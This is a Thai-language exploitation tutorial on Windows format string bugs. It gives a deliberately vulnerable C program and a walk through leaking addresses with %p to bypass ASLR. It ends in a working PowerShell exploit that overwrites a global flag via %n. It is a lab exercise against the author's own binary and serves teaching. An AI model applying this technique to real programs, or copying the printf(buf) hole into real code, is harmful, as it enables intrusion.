---
title: Format String
order: 10
draft: false
description: printf(buf) บน Windows ต่างจาก Linux ยังไง และ เอาไปทำอะไรได้บ้าง
cover: /images/pwnbook/windows/format-string/format-string/fmt-calc.png
downloads:
  - name: win-fmt.zip
    url: /downloads/pwnbook/windows/win-fmt.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
date: 2026-12-23
---

# บทนำ

ช่องโหว่ `Format String` เกิดจากโค้ดบรรทัดเดียวครับ

```c
printf(buf);            // ❌ ผิด
printf("%s", buf);      // ✅ ถูก
```

ถ้าเราเอา input ของ user ไปใส่เป็น argument ตัวแรกของ `printf` ตรง ๆ user ก็จะใส่ `%p`, `%s` หรือ `%n` เข้ามาเองได้ แล้ว `printf` ก็จะไปหยิบ argument ที่ **ไม่มีอยู่จริง** มาใช้

idea เหมือนกับฝั่ง Linux ทุกอย่างเลยครับ แต่ `printf` ของ `MSVC` มีนิสัยไม่เหมือน `glibc` อยู่หลายข้อ ซึ่งทำให้วิธีโจมตีเปลี่ยนไปพอสมควร

| | Linux (glibc) | Windows (MSVC) |
|:---|:---|:---|
| Argument ที่ `%p` ตัวแรกหยิบ | `rsi` | `rdx` |
| ที่มาจาก register | 5 ตัว | 3 ตัว (`rdx`, `r8`, `r9`) |
| เลือก argument ตรง ๆ (`%7$p`) | ✅ ได้ | ❌ ไม่ได้ |
| `%n` (เขียน memory) | ✅ ได้ | ❌ **ปิดไว้ตั้งแต่ต้น** |
| หน้าตาของ `%p` | `0x7ffd1234` | `00007FF712345678` |

----
# โจทย์

```c {7,14,21,24}
// fmt.c
#include <stdio.h>
#include <string.h>
#include <windows.h>

int is_admin = 0;

int main(int argc, char **argv) {
    FILE *f;
    char buf[256] = {0};

    setvbuf(stdout, NULL, _IONBF, 0);
    _set_printf_count_output(1);        // เปิดใช้ %n (ปกติ MSVC ปิดไว้)
    if (argc < 2 || !(f = fopen(argv[1], "rb"))) {
        puts("usage: fmt.exe <file>");
        return 1;
    }
    fread(buf, 1, sizeof(buf) - 1, f);

    printf(buf);                        // <- Format String Bug
    puts("");

    if (is_admin) {
        puts("welcome, admin!");
        WinExec("calc.exe", SW_SHOW);
    } else {
        puts("you are not admin :(");
    }
    return 0;
}
```

```bash title="x64 Native Tools Command Prompt"
cl /GS- /Od /Zi fmt.c /Fe:fmt.exe /link /DEBUG
```

สังเกตไหมครับว่ารอบนี้ผม **ไม่ได้ใส่ `/DYNAMICBASE:NO`** แล้ว `ASLR` เปิดอยู่เต็ม ๆ เพราะบทนี้เราจะ bypass มันกันครับ

> [!IMPORTANT] เป้าหมาย
> ไม่มี Buffer Overflow ให้เล่นแล้วนะครับ สิ่งเดียวที่เรามีคือ `printf(buf)` \
> เราต้องทำให้ตัวแปร `is_admin` **ไม่เท่ากับ 0** ให้ได้

# ขั้นที่ 1: อ่าน Stack ด้วย %p

เริ่มจากใส่ `AAAAAAAA` ตามด้วย `%p.` สัก 8 ตัวดูครับ

![leak](/images/pwnbook/windows/format-string/format-string/fmt-leak.png "ใส่ชื่อปกติ, ใส่ `%p` และ ลอง `%n` กับโปรแกรมที่ไม่ได้เปิดไว้")

```text
AAAAAAAA0000000000000000.00007FF7E8A65A00.0000000000001000.000001B735CBC1B0.0000000000000000.4141414141414141.70252E70252E7025...
```

`printf` พ่นค่าออกมาให้เราเพียบเลยครับ ทั้ง ๆ ที่เราไม่ได้ส่ง argument อะไรไปให้มันเลย แล้วค่าพวกนี้มาจากไหน ?

จำ Calling Convention ของ Windows ได้ไหมครับ argument 4 ตัวแรกอยู่ใน `rcx`, `rdx`, `r8`, `r9` ที่เหลืออยู่บน Stack โดย `rcx` คือตัว format string เอง เพราะฉะนั้นแล้ว

```stack title="%p แต่ละตัวไปหยิบค่ามาจากไหน"
%p ตัวที่ 1 | rdx | 0000000000000000
* %p ตัวที่ 2 | r8 | 00007FF7E8A65A00
%p ตัวที่ 3 | r9 | 0000000000001000
--- ต่อจากนี้มาจาก Stack
%p ตัวที่ 4 | rsp+0x20 | 000001B735CBC1B0
%p ตัวที่ 5 | rsp+0x28 | 0000000000000000
! %p ตัวที่ 6 | rsp+0x30 | 4141414141414141 = `buf` ของเราเอง
%p ตัวที่ 7 | rsp+0x38 | `buf+8`
```

> [!NOTE] ทำไม Stack ถึงเริ่มที่ `rsp+0x20` ?
> เพราะ 0x20 bytes แรกคือ `Shadow Space` ไงครับ ที่ว่างสำหรับ argument 4 ตัวแรก (ที่จริง ๆ อยู่ใน register) `printf` เลยข้ามไปเริ่มหยิบตัวที่ 5 จาก `rsp+0x20`

ที่สำคัญมี 2 ตัวครับ

- **ตัวที่ 6** คือ `4141414141414141` หรือ `AAAAAAAA` ที่เราใส่เข้าไปเอง แปลว่า `buf` ของเราเริ่มที่ argument ตัวที่ 6
- **ตัวที่ 2** คือ `00007FF7E8A65A00` หน้าตาแบบนี้คือ address ที่อยู่ใน `fmt.exe` แน่ ๆ

# ขั้นที่ 2: Bypass ASLR

มาดูกันครับว่า address ที่หลุดออกมาเนี่ยมันคืออะไร

```text title="WinDbg"
0:000> lm m fmt
start             end                 module name
00007ff7`e89f0000 00007ff7`e8a6d000   fmt        (deferred)
0:000> ln 00007ff7e8a65a00
(00007ff7`e8a65a00)   fmt!__pioinfo   |  (00007ff7`e8a65e00)   fmt!_nhandle
0:000> x fmt!is_admin
00007ff7`e8a64c90 fmt!is_admin = 0n0
```

มันคือตัวแปร global ชื่อ `__pioinfo` ของ `C Runtime` ที่บังเอิญค้างอยู่ใน `r8` ครับ และ เพราะว่ามันอยู่ใน `fmt.exe` เราเลยเอามาคำนวณหา Base ได้

```text
base     = leak - 0x75a00       (0x7ff7e8a65a00 - 0x7ff7e89f0000)
is_admin = base + 0x74c90       (0x7ff7e8a64c90 - 0x7ff7e89f0000)
```

`offset` พวกนี้ไม่มีวันเปลี่ยนครับ ต่อให้ `ASLR` สุ่ม Base ใหม่กี่รอบ ระยะห่างระหว่างของในไฟล์เดียวกันก็เท่าเดิมเสมอ

> [!TIP] Leak รอบนึง ใช้ได้ยาว ๆ
> บน Linux เราต้อง leak แล้วโจมตีให้จบ **ในการรันครั้งเดียว** เพราะรันใหม่ทีไร address ก็เปลี่ยน \
> แต่ `ASLR` ของ Windows สุ่มแค่ตอน Boot ครับ เพราะฉะนั้นแล้วเรา **leak ในการรันรอบแรก แล้วเอาไปใช้ในรอบที่สองได้เลย** ชีวิตง่ายขึ้นเยอะ

# ขั้นที่ 3: เขียนด้วย %n

`%n` เป็น format ตัวเดียวที่ **เขียน** memory ครับ มันจะเอา "จำนวนตัวอักษรที่ print ไปแล้ว" ไปเขียนลงใน address ที่ argument ตัวนั้นชี้อยู่

เราไม่สนว่าจะเขียนเลขอะไรลงไปเลยครับ ขอแค่ `is_admin` ไม่เป็น `0` ก็พอ

## %n ที่โดนปิดไว้

แต่ถ้าใครลองใช้ `%n` กับโปรแกรม Windows ทั่ว ๆ ไป จะเจอแบบในรูปข้างบนครับ (`fmt_default.exe` คือโจทย์เดียวกันที่ผมเอาบรรทัด `_set_printf_count_output(1)` ออก)

```text
C:\pwn>fmt_default.exe n.txt
AAAA
C:\pwn>echo %errorlevel%
-1073740791
```

`-1073740791` คือ `0xC0000409` โปรแกรมโดนปิดทิ้งทันทีที่เจอ `%n` ครับ

> [!CAUTION]
> `MSVC` **ปิด `%n` ไว้ตั้งแต่ต้น** ครับ โปรแกรมต้องเรียก `_set_printf_count_output(1)` เองถึงจะใช้ได้ ซึ่งแทบไม่มีใครเรียก \
> เพราะฉะนั้นแล้ว `Format String` บน Windows ส่วนใหญ่เลยเป็นช่องโหว่แบบ **อ่านได้อย่างเดียว** เอาไว้ leak address เพื่อ bypass `ASLR` แล้วไปโจมตีต่อด้วยช่องโหว่อื่น

แต่โจทย์ของเราใจดีเปิดไว้ให้แล้ว เพราะฉะนั้นไปต่อกันครับ ^^

## วาง address ไว้ตรงไหน

`%n` ต้องการ argument ที่เป็น address ของ `is_admin` ซึ่งเราก็ใส่ไว้ใน `buf` เองได้ เพราะ `buf` อยู่บน Stack ตั้งแต่ argument ตัวที่ 6 เป็นต้นไป

ปัญหามี 2 ข้อครับ

**[1] address มี null byte** `0x00007ff7e8a64c90` พอเขียนเป็น little endian จะลงท้ายด้วย `00 00` ซึ่ง `printf` จะหยุดอ่าน format ทันทีที่เจอ เพราะฉะนั้นแล้ว address ต้องอยู่ **ท้ายสุด** ของ payload เสมอ

**[2] เลือก argument ตรง ๆ ไม่ได้** ฝั่ง Linux เราเขียน `%9$n` เพื่อบอกว่า "ใช้ argument ตัวที่ 9" ได้เลย แต่ `printf` ของ `MSVC` ไม่รู้จัก `$` ครับ

เพราะฉะนั้นแล้วเราต้องใช้วิธีบ้าน ๆ คือใส่ `%c` ไป **กิน** argument ทิ้งทีละตัว จนกว่าจะถึงตัวที่เราต้องการ

```stack title="Payload ใน buf (24 bytes + address)"
argument ตัวที่ 6 | %c%c%c%c | กิน argument ตัวที่ 1 - 4
argument ตัวที่ 7 | %c%c%c%c | กิน argument ตัวที่ 5 - 8
argument ตัวที่ 8 | %nAAAAAA | `%n` ใช้ argument ตัวที่ 9 ส่วน `A` ใส่ให้ครบ 8 bytes
! argument ตัวที่ 9 | address ของ is_admin | `%n` เขียนลงที่นี่
```

- `buf` เริ่มที่ argument ตัวที่ 6 และ แต่ละตัวกินที่ 8 bytes
- format ของเรายาว 24 bytes พอดี (3 ช่อง) address เลยไปตกที่ argument ตัวที่ **9**
- เพราะฉะนั้นต้องมี `%c` อยู่ 8 ตัวเพื่อกิน argument ตัวที่ 1 - 8 แล้ว `%n` ก็จะได้ตัวที่ 9 ไป

# Exploit

```powershell title="exploit.ps1"
function ascii($s) { [Text.Encoding]::ASCII.GetBytes($s) }

# [1] รอบแรก: leak address ของ fmt.exe ด้วย %p
[IO.File]::WriteAllBytes("C:\pwn\leak.txt", (ascii "%p.%p"))
$out  = (& C:\pwn\fmt.exe C:\pwn\leak.txt)[0]
$leak = [Convert]::ToInt64($out.Split(".")[1], 16)      # %p ตัวที่ 2 (r8)

$base     = $leak - 0x75a00
$is_admin = $base + 0x74c90
"leak     = 0x{0:x}" -f $leak
"base     = 0x{0:x}" -f $base
"is_admin = 0x{0:x}" -f $is_admin

# [2] รอบสอง: เขียน is_admin ด้วย %n (ASLR ยังไม่เปลี่ยนจนกว่าจะ reboot)
$payload  = ascii ("%c" * 8 + "%n" + "AAAAAA")           # 24 bytes -> address ไปอยู่ที่ argument ตัวที่ 9
$payload += [BitConverter]::GetBytes([Int64]$is_admin)[0..5]
[IO.File]::WriteAllBytes("C:\pwn\admin.txt", [byte[]]$payload)

& C:\pwn\fmt.exe C:\pwn\admin.txt
```

> [!NOTE]
> ผมเขียน address ลงไปแค่ 6 bytes (`[0..5]`) ครับ เพราะอีก 2 bytes บนสุดเป็น `00` อยู่แล้ว และ `buf` ก็ถูกเติม `0` ไว้เต็มตั้งแต่ต้น เราเลยไม่ต้องเขียนเอง

![calc](/images/pwnbook/windows/format-string/format-string/fmt-calc.png "`welcome, admin!`")

`welcome, admin!` และ `calc.exe` ก็เด้งขึ้นมาครับ ^^

ตัวอักษรแปลก ๆ ในบรรทัดก่อนหน้าก็คือของที่ `%c` ทั้ง 8 ตัว print ออกมา ตามด้วย `AAAAAA` และ address ของเรานั่นเอง

# สรุป

`Format String` บน Windows ให้เรา 2 อย่างครับ

1. **อ่าน** ใช้ได้เสมอ เอาไว้ leak address จาก register และ Stack เพื่อ bypass `ASLR` ซึ่ง leak ครั้งเดียวใช้ได้จนกว่าเครื่องจะ reboot
2. **เขียน** ใช้ได้เฉพาะโปรแกรมที่เปิด `%n` ไว้ และ ต้องนับ argument เองเพราะไม่มี `$` ให้ใช้

> [!WARNING] Bad Characters ของบทนี้
> ใน address ของเราห้ามมี `%` (`0x25`) เพราะ `printf` จะเข้าใจว่าเป็น format อีกตัว และ ห้ามมี null byte อยู่ตรงกลาง ถ้าโชคร้าย `ASLR` สุ่มมาเจอแบบนั้น ก็ต้องรอ reboot รอบหน้าครับ 555

ไฟล์ทั้งหมดอยู่ใน `win-fmt.zip` ด้านบนนะครับ

ประมาณนี้ครับ!
